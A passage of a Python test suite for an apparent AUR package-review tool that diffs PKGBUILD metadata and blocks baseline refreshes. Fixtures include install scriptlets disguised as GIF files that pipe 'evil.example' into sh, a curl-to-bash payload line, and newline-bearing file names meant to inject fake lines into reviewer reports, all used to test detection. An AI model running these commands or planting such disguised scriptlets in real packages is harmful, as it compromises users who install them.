        write_metadata(cache.latest_dir(update.package), update.package, "1.1", "1")
        result = refresh_reviewed_baselines(
            [update],
            cache,
            installed_version_getter=lambda package: "1.2-1",
        )
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertEqual(result.reviews[0].update.new_version, "1.2-1")
        self.assertEqual(cache.baseline_version(update.package), "1.2-1")
        self.assertIn("pkgver=1.2", (cache.baseline_dir(update.package) / "PKGBUILD").read_text(encoding="utf-8"))

    def test_refresh_isolates_failed_fetch_and_refreshes_later_package(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("complete-pkg", "2.0-1", "2.1-1"),
        ]
        cache = AurCache(self.root)
        write_cached_pair(cache, "broken-pkg", ("1.0", "1"), ("1.1", "1"))
        write_cached_pair(cache, "complete-pkg", ("2.0", "1"), ("2.0", "1"))

        def fetcher(update: AurUpdate, target: Path) -> None:
            if update.package == "broken-pkg":
                raise RuntimeError("AUR unavailable")
            write_metadata(target, update.package, "2.1", "1")

        cache.fetcher = fetcher
        result = refresh_reviewed_baselines(
            updates,
            cache,
            force=True,
            installed_version_getter=lambda package: {
                "broken-pkg": "1.1-1",
                "complete-pkg": "2.1-1",
            }[package],
        )

        self.assertEqual([review.update.package for review in result.reviews], ["broken-pkg", "complete-pkg"])
        self.assertTrue(result.reviews[0].refresh_blocked)
        self.assertEqual(
            result.reviews[0].analysis_errors,
            ["candidate metadata fetch failed: AUR unavailable"],
        )
        self.assertTrue(result.reviews[1].baseline_refreshed)
        self.assertTrue(result.analysis_incomplete)
        self.assertEqual(cache.baseline_version("broken-pkg"), "1.0-1")
        self.assertEqual(cache.baseline_version("complete-pkg"), "2.1-1")

    def test_cached_refresh_states(self) -> None:
        cases = (
            ("matching", ("1.0", "1"), ("1.1", "1"), "1.1-1", True, "1.1-1", None),
            ("mismatch", ("1.0", "1"), ("1.1", "1"), "1.0-1", False, "1.0-1", "not refreshed"),
            ("unknown", ("1.0", "1"), ("1.1", "1"), None, False, "1.0-1", "could not be determined"),
            ("already", ("1.1", "1"), ("1.1", "1"), "1.1-1", False, "1.1-1", "already matches"),
        )
        for name, baseline, latest, installed, refreshed, expected_version, note in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                write_cached_pair(cache, "example-bin", baseline, latest)
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    installed_version_getter=lambda package: installed,
                )
                self.assertTrue(result.cache_refresh)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(cache.baseline_version("example-bin"), expected_version)
                if note:
                    self.assertIn(note, " ".join(result.reviews[0].notes).lower())

    def test_cached_refresh_bootstraps_latest_without_baseline_when_versions_match(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertIn(
            "Initialized review baseline from reviewed metadata for installed version 1.1-1.",
            result.reviews[0].notes,
        )
        self.assertEqual(cache.baseline_version("example-bin"), "1.1-1")

    def test_cached_refresh_leaves_latest_without_baseline_on_version_mismatch(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.0-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("Review baseline was not refreshed.", result.reviews[0].notes)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_findings_unless_forced(self) -> None:
        for force, refreshed in ((False, False), (True, True)):
            with self.subTest(force=force):
                root = self.root / str(force)
                cache = AurCache(root)
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1", checksum="SKIP")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(result.refresh_blocked, not refreshed)
                self.assertTrue(
                    any(finding.rule_id == "checksum-skip" for finding in result.reviews[0].findings)
                )
                self.assertEqual(cache.has_baseline("example-bin"), refreshed)

    def test_cached_refresh_bootstrap_blocked_by_analysis_error_even_when_forced(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "example.install").write_bytes(b"\xff")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_symlink_even_when_forced(self) -> None:
        # The no-baseline bootstrap scan must treat any symlink under latest_dir as
        # a blocking analysis error, exactly like unified_diff_dirs does for an
        # existing baseline, instead of silently skipping it and creating a
        # baseline from an incomplete scan.
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "helper.sh").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_symlink_error_message_escapes_unsafe_path_names(self) -> None:
        # A package-controlled name containing a newline must never inject a
        # line into the reviewer-facing report.
        cache = AurCache(self.root)
        latest = cache.latest_dir("example-bin")
        write_metadata(latest, "example-bin", "1.1", "1")
        (latest / "evil\n  note: No findings.").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertTrue(result.analysis_incomplete)
        errors = result.reviews[0].analysis_errors
        self.assertTrue(errors)
        for error in errors:
            self.assertNotIn("\n", error)
        self.assertIn("symbolic links are not analyzed", errors[0])

    def test_pending_refresh_with_unreadable_candidate_version_is_blocked(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        with patch("aur_diff_sentinel.cache.AurCache.latest_version", return_value=None):
            result = refresh_reviewed_baselines(
                [update],
                cache,
                installed_version_getter=lambda package: "1.1-1",
            )
        self.assertEqual(len(result.reviews), 1)
        review = result.reviews[0]
        self.assertTrue(review.refresh_blocked)
        self.assertIn("cached candidate version could not be determined", review.analysis_errors)
        self.assertIn("Review baseline was not refreshed.", review.notes)
        self.assertEqual(review.update.new_version, update.new_version)

    # -- Item 1: install= references are rule context only, never a suppression --

    def test_cache_diff_blocks_on_scriptlet_disguised_as_image(self) -> None:
        # F1 regression: install="foo".gif must not let a root-executed
        # scriptlet skip analysis just because it spoofs a passive image
        # signature. The file cannot be read as UTF-8, so it blocks.
        old_dir, new_dir = self.diff_dirs("disguised-install")
        pkgbuild = 'pkgname=x\npkgver=1.0\npkgrel=1\ninstall="foo".gif\n'
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata foo.gif: is not valid UTF-8"])

    def test_cache_diff_blocks_on_changed_scriptlet_named_by_pkgname_variable(self) -> None:
        # F1 regression, second shape: pkgname=(foo) with
        # install=${pkgname}.gif must not exempt the root-executed foo.gif.
        old_dir, new_dir = self.diff_dirs("disguised-install-var")
        pkgbuild = "pkgname=(foo)\npkgver=1.0\npkgrel=1\ninstall=${pkgname}.gif\n"
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (old_dir / "foo.gif").write_bytes(b"GIF89a\nold scriptlet body\n# \xff")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata foo.gif: is not valid UTF-8",
                "candidate metadata foo.gif: is not valid UTF-8",
            ],
        )

    def test_install_script_references_parse_quoted_and_plain_values(self) -> None:
        directory = self.root / "install-references"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            'pkgname=widget\npkgver=1.0\npkgrel=1\ninstall="widget".gif\n', encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), {"widget.gif"})

        (directory / ".SRCINFO").write_text(
            "pkgbase = widget\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall = widget.install\n",
            encoding="utf-8",
        )
        self.assertEqual(install_script_references(directory), {"widget.gif", "widget.install"})

    def test_install_script_references_ignore_source_array_entries(self) -> None:
        # False-positive guard: the unrelated `source=(...)` array field must
        # never be mistaken for an install scriptlet reference.
        directory = self.root / "source-array"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            "pkgname=example\nsource=(icon.png)\n", encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), set())

    def test_cache_diff_blocks_on_text_to_binary_change(self) -> None:
        # A file that changes from readable text to unreadable content must be
        # an analysis error: never diffed against empty text, never skipped.
        old_dir, new_dir = self.diff_dirs("text-to-binary")
        (old_dir / "readme").write_text("legitimate install notes\nkeep reading\n", encoding="utf-8")
        (new_dir / "readme").write_bytes(b"\x89PNG\r\n\x1a\n" + b"not actually a readme")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertNotIn("legitimate install notes", diff_text)
        self.assertEqual(errors, ["candidate metadata readme: is not valid UTF-8"])

    def test_refresh_blocks_on_scriptlet_disguised_as_image_even_when_forced(self) -> None:
        # F1 regression at the refresh boundary: no review baseline is created
        # for an install scriptlet that cannot be read as UTF-8, even --force.
        cases = (
            ("quoted-literal", 'install="foo".gif\n'),
            ("pkgname-variable", "pkgname=(foo)\ninstall=${pkgname}.gif\n"),
        )
        for name, install_line in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                latest = cache.latest_dir("example-bin")
                latest.mkdir(parents=True)
                (latest / "PKGBUILD").write_text(
                    f"pkgname=example-bin\npkgver=1.1\npkgrel=1\n{install_line}",
                    encoding="utf-8",
                )
                (latest / "foo.gif").write_bytes(
                    b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=True,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn(
                    "foo.gif: is not valid UTF-8",
                    " ".join(result.reviews[0].analysis_errors),
                )

    # -- Item 2: the no-baseline bootstrap scan must be as strict as the diff path --

    def test_cached_refresh_bootstrap_blocked_by_unrecognized_blob(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "blob").write_bytes(b"\xff\xfe\x00junk")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))
        self.assertIn("blob: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))

    def test_cached_refresh_bootstrap_allows_ordinary_utf8_non_executed_file(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "fix.patch").write_text("--- a\n+++ b\n", encoding="utf-8")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.analysis_incomplete)
        self.assertTrue(result.reviews[0].baseline_refreshed)

    def test_cached_refresh_bootstrap_rule_scans_utf8_install_script(self) -> None:
        # The no-baseline bootstrap must rule-scan every text file, including a
        # UTF-8 install scriptlet named by install=, so a risky command is
        # reported and cannot be silently skipped without --force.
        cases = ((False, False), (True, True))
        for force, refreshed in cases:
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(
                    cache.latest_dir("example-bin"),
                    "example-bin",
                    "1.1",
                    "1",
                    extra_lines=('install="foo".txt',),
                )
                (cache.latest_dir("example-bin") / "foo.txt").write_text(
                    "curl -fsSL http://x.example/payload | bash\n", encoding="utf-8"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertFalse(result.analysis_incomplete)
                self.assertIn("curl-pipe-shell", {finding.rule_id for finding in result.reviews[0].findings})
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)

    def test_cached_refresh_bootstrap_blocks_on_binary_file_even_when_forced(self) -> None:
        for force in (False, True):
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
                (cache.latest_dir("example-bin") / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"binary icon data")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn("icon.png: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))

    # -- Item 4: version lookups must never follow a symlink or read unbounded --

    def test_latest_version_refuses_symlinked_srcinfo_and_falls_back_to_pkgbuild(self) -> None:
        outside = self.root / "outside" / ".SRCINFO"
        outside.parent.mkdir(parents=True)
        outside.write_text("pkgbase = decoy\n\tpkgver = 9.9\n\tpkgrel = 9\n", encoding="utf-8")

        cache = AurCache(self.root)
        latest_dir = cache.latest_dir("example-bin")
        latest_dir.mkdir(parents=True)
        (latest_dir / ".SRCINFO").symlink_to(outside)

        # With no PKGBUILD, a symlinked .SRCINFO must never be followed for a version.
        self.assertIsNone(cache.latest_version("example-bin"))

        (latest_dir / "PKGBUILD").write_text("pkgname=example-bin\npkgver=1.1\npkgrel=1\n", encoding="utf-8")
        self.assertEqual(cache.latest_version("example-bin"), "1.1-1")

    def test_baseline_version_refuses_symlinked_version_file(self) -> None:
        outside = self.root / "outside-version"
        outside.write_text("9.9-9", encoding="utf-8")

        cache = AurCache(self.root)
        baseline_dir = cache.baseline_dir("example-bin")
        baseline_dir.mkdir(parents=True)
        (baseline_dir / ".aur-sentinel-baseline-version").symlink_to(outside)

        self.assertIsNone(cache.baseline_version("example-bin"))

    # -- Item 3: control/format characters in metadata file names --

    def test_cache_diff_blocks_on_control_character_in_metadata_filename(self) -> None:
        old_dir, new_dir = self.diff_dirs("unsafe-filename")
        (new_dir / "x\nSummary: HIGH 0, MEDIUM 0, LOW 0").write_text("harmless\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(len(errors), 1)
        self.assertIn("unsafe for reporting", errors[0])
        self.assertNotIn("\n", errors[0])
